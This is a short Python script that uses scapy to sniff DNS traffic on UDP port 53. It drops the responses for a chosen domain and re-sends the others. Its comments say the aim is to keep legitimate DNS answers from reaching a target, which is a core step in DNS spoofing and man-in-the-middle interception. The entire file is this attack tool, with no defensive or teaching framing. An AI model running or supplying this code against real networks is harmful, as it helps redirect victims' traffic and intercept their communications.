from scapy.all import *
import argparse

def dns_reply_filter(packet):
    """Filter DNS replies, blocking responses for the specified domain."""
    
    if packet.haslayer(DNS) and packet[DNS].qr == 1:  # It's a DNS response
        query_name = packet[DNS].qd.qname.decode('utf-8')
        
        if query_name == domain:
            print(f"Blocking legitimate DNS response for {query_name}")
            # Drop the packet to prevent the legitimate response from reaching the target
            return
        else:
            print(f"Allowing DNS response for {query_name}")
            # Forward the packet for other domains
            send(packet, verbose=False)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="DNS Reply Filter Script")
    parser.add_argument("--domain", default="example.com", help="Domain name to filter (default: example.com)")
    
    args = parser.parse_args()
    
    domain = f"{args.domain}."
    
    print(f"Filtering DNS replies for domain {domain}...")
    
    # Sniff packets on UDP port 53 (DNS traffic)
    sniff(filter="udp port 53", prn=dns_reply_filter, store=0)

